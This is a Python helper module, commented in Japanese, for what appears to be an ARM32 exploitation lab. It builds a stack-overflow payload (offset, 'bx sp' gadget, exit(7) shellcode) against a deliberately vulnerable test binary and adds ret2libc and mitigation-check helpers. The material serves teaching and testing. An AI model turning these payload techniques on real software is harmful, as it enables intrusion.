"""armhf の共通部品（定数・起動・checksec の照合・シェルコード）。

`from .common import *` で使う。aarch64 の `levels_aarch64/common.py` と役割は同じだが、
ISA が違うので定数もシェルコードも別物。
"""
import json
import re
import subprocess

import time

from pwn import asm, context, flat, log, p32

# **グローバルの arch は書き換えない。** ここで `context.clear(arch="arm")` すると、
# 同じプロセスで levels_x64 / levels_aarch64 を import したときにアセンブラが入れ替わり、
# import 順で `no such instruction: 'svc'` になる（テストの実行順で実際に踏んだ）。
# アセンブルする側が `with context.local(arch=…)` で囲む。
context.log_level = "info"

from armhfqemu import binary, process, spawn  # noqa: E402,F401

# ---- 題材の形（実測）--------------------------------------------------------
# `hello.c` の main は buf[256] を sp に取り、保存 lr は buf+260 にある。
# 260 バイトで `pop {r4, pc}` の pc を上書きできる（cyclic と gdb-multiarch で実測）。
OFF_PC = 260
# `bx sp` ガジェットのアドレス（-no-pie で固定）。ビルドしたら nm で照合する。
GADGET_JUMP_SP = 0x00010488
# ガジェットが飛ぶ先は「pc を pop した直後の sp」= buf+264。
OFF_SHELLCODE = OFF_PC + 4
# read() 版（hello_armhf_read, Lv10 ret2libc）は局所変数が1つ増えるので戻り先が 4 バイトずれる。
# vuln の epilogue は `add r7, r7, #264 ; mov sp, r7 ; pop {r7, pc}` で、
# buf = r7+4 なので pc は buf+268 から読まれる（実測: 264 に書いた値が pc になった）。
OFF_PC_READ = 264
# スタック上のコードが「本当に走った」ことの証拠にする終了コード。
# marker 文字列は使わない: ペイロードの中に marker を置くと、題材の
# `printf("%s\n", buf)` がそのまま出力してしまい、実行していなくても
# 成功に見える（実際に2回踏んだ）。終了コードなら取り違えようがない。
EXIT_CODE = 7




def use_arch() -> None:
    """このアーキのグローバル `context` を設定する（段階を走らせる直前に呼ぶ）。

    import 時に設定すると、同じプロセスで別アーキを import した順でアセンブラと語長が
    入れ替わる（`no such instruction: 'svc'` / `flat()` が 4 バイトで詰める / `ROP()` が
    `pack(): number does not fit within word_size` で落ちる）。**走らせる直前に固定する**のが
    唯一 import 順に依らない置き方。呼び出しは `run_level()` の1か所。
    """
    context.clear(arch="arm", os="linux")
    context.log_level = "info"

def flat_arch(*args, **kw):
    """このアーキの `context` で `flat()` する（グローバルを汚さない）。

    `flat()` は int を `context.arch` の語長で詰めるので、グローバルの arch が
    `i386`（pwntools の既定）のままだと **4 バイトで詰めて壊れる**。T432 で import 時の
    `context.clear(arch=…)` をやめたときに実際に踏んだ（x64 Lv3/Lv5/Lv6/Lv21 が落ちた）。
    """
    with context.local(arch="arm", os="linux"):
        return flat(*args, **kw)

def shellcode() -> bytes:
    """`exit(7)` するだけのコード（12 バイト）。走った証拠を終了コードで残す。

    **対話シェルにしない理由**: 題材は `while (scanf("%s", buf) == 1)` なので、
    main が戻るのは EOF のときだけ。シェルを起こす頃には stdin が閉じていて、
    `/bin/sh` を execve しても即座に終わる（コマンドを送れない）。だから aarch64 の
    `gadget_exec_cmd` と同じく「走った証拠を残して exit」にする。

    **文字列を書かない理由**: marker を write() すると、その文字列をペイロードに
    置くことになり、題材の `printf("%s\n", buf)` が先に出力してしまう。すると
    「実行していないのに成功」に見える（偽陽性を2回踏んだ）。終了コード 7 なら
    そんな取り違えは起きない。

    **空白バイト**: `scanf("%s")` は 0x09-0x0d と 0x20 で入力を切る。`mov r0, #7` と
    `mov r7, #1` はどちらも空白を含まない（`mov r2, #…` は Rd=2 で 0x20 が入るので、
    長さを扱う write 系はこの題材では書けない）。
    """
    # グローバルの `context` に頼らない。levels_x64.common を import すると
    # `context.clear(arch="amd64")` が走るので、import 順でアセンブラが変わり
    # `no such instruction: 'svc'` になる（テストの実行順で実際に踏んだ）。
    with context.local(arch="arm", os="linux"):
        return asm(
            """
            mov r0, #7
            mov r7, #1
            svc #0
            """
        )


def gadget_address(name: str = "hello_armhf") -> int:
    """ビルド済みバイナリから `armhf_jump_sp` のアドレスを読む（食い違いの検出用）。"""
    out = subprocess.run(
        ["arm-linux-gnueabihf-nm", binary(name)],
        capture_output=True, text=True, check=True, timeout=20,
    ).stdout
    for line in out.splitlines():
        parts = line.split()
        if len(parts) == 3 and parts[2] == "armhf_jump_sp":
            return int(parts[0], 16)
    raise RuntimeError(f"armhf_jump_sp が {name} に無い（make armhf した？）")


def elf_facts(name: str) -> dict:
    """readelf から relro / canary / nx / pie を読む（checksec の代替）。

    CI（GitHub の ubuntu-26.04 ランナー、両アーキ）では `checksec --output=json` が
    **ARM32 の ELF で exit 2** になる（実測。手元の 2.6.0 は読める）。ホストの
    ネイティブ・アーキ以外を扱えない版があるため、ここは readelf で自前に判定する。
    """
    path = binary(name)

    def run(*args) -> str:
        return subprocess.run(["arm-linux-gnueabihf-readelf", *args, path],
                              capture_output=True, text=True, check=True, timeout=20).stdout

    hdr = run("-hW")
    pie = "yes" if re.search(r"Type:\s+DYN", hdr) else "no"

    # FORTIFY_SOURCE は `-O1` 以上でないと効かない。効いていれば printf が
    # `__printf_chk` に置き換わり、動的シンボルに現れる（ARM32 の checksec 代替として自前で見る）。
    fortify = "yes" if "__printf_chk" in run("-sW") else "no"

    phdr = run("-lW")
    nx = "no"
    for line in phdr.splitlines():
        parts = line.split()
        if parts and parts[0] == "GNU_STACK" and len(parts) >= 2:
            nx = "no" if "E" in parts[-2] else "yes"
            break
    has_relro = "GNU_RELRO" in phdr
    bind_now = "BIND_NOW" in run("-dW")
    relro = ("full" if bind_now else "partial") if has_relro else "no"
    canary = "yes" if "stack_chk_fail" in run("-sW") else "no"
    return {"relro": relro, "canary": canary, "nx": nx, "pie": pie,
            "fortify_source": fortify}


def checksec(name: str) -> dict:
    """checksec --output=json を読み、読めない環境では readelf に落ちる。"""
    try:
        cp = subprocess.run(["checksec", "--file=" + binary(name), "--output=json"],
                            capture_output=True, text=True, timeout=20)
        if cp.returncode == 0 and cp.stdout.strip().startswith("{"):
            return list(json.loads(cp.stdout).values())[0]
        log.warning(f"checksec が {name} を読めない（rc={cp.returncode}）。readelf で代替する")
    except FileNotFoundError:
        log.warning("checksec が無い。readelf で代替する")
    except subprocess.TimeoutExpired:
        log.warning("checksec が 20 秒で返らない。readelf で代替する")
    return elf_facts(name)


def preflight(name: str, expect: dict) -> bool:
    """段階を実行する前に、ビルドの緩和策が台帳の期待値と一致するか見る。"""
    try:
        got = checksec(name)
    except Exception as e:                    # noqa: BLE001
        log.failure(f"checksec が読めない: {e}（make armhf した？）")
        return False
    ok = True
    for key, want in expect.items():
        have = got.get(key)
        if str(have) != str(want):
            log.failure(f"{name}: {key} が {have!r}（期待 {want!r}）")
            ok = False
    if ok:
        log.info(f"{name}: " + " ".join(f"{k}={got.get(k)}" for k in expect))
    return ok


def make_payload() -> bytes:
    """Lv1〜Lv3 で使う共通のペイロード（260 バイト + `bx sp` のアドレス + コード）。"""
    return flat(b"A" * OFF_PC, p32(GADGET_JUMP_SP), shellcode())


def runs_code(name: str) -> bool:
    """ペイロードを撃って、スタック上のコードが走ったか（終了コード 7 で判定）。

    stdin を閉じて main を戻すのが要点（題材は EOF でしか return しない）。
    """
    io = spawn(name)
    io.sendline(make_payload())
    io.shutdown("send")
    io.recvall(timeout=8)
    rc = io.poll()
    io.close()
    if rc != EXIT_CODE:
        log.info(f"{name}: rc={rc}（{EXIT_CODE} でない＝コードまで届いていない）")
        return False
    return True



# ---- libc（ret2libc 用）-----------------------------------------------------
# 題材は No PIE でも libc のベースは qemu が固定する（実測 0x40860000）。
# ただし値を焼き込むと環境が変わったときに黙って壊れるので、起動中プロセスの
# /proc/<pid>/maps から取る。
# 実体は armhfqemu 側に置く（3アーキで同じ入口にするため。二重定義をやめた）
from armhfqemu import LIBC_PATH, guest_base, libc_base, libc_elf  # noqa: F401,E402


def find_gadget(pattern: bytes, lo: int = 0x1000) -> int:
    """libc の中からバイト列を探してオフセットを返す（0x1000 未満のヘッダは除く）。"""
    with open(LIBC_PATH, "rb") as fp:
        data = fp.read()
    off = data.find(pattern, lo)
    if off < 0:
        raise RuntimeError(f"ガジェットが見つからない: {pattern.hex()}")
    return off


def clean_addr(addr: int) -> bool:
    """scanf("%s") が切らない4バイトか（0x09-0x0d と 0x20 を含まない）。"""
    return not any(b in (9, 10, 11, 12, 13, 32) for b in addr.to_bytes(4, "little"))

__all__ = [
    "OFF_PC", "OFF_PC_READ", "OFF_SHELLCODE", "GADGET_JUMP_SP", "EXIT_CODE",
    "shellcode", "gadget_address", "elf_facts", "checksec", "preflight",
    "make_payload", "runs_code",
    "LIBC_PATH", "libc_base", "libc_elf", "find_gadget", "clean_addr",
    "binary", "process", "spawn", "asm", "flat", "flat_arch", "p32", "log", "time",
]


# 段階は「落ちること」が期待の場面が多い（SIGSEGV / abort を意図的に起こす）。core を残すと
# 1本あたり 11MB が積み上がる（実測: 782 本 ＝ 7.3GB、`verify*.sh` の ulimit だけでは
# `make lv` のような単発実行が漏れる）。ここでプロセス自身の上限を下げておく。
try:
    import resource
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))
except Exception:          # 環境によっては下げられない
    pass
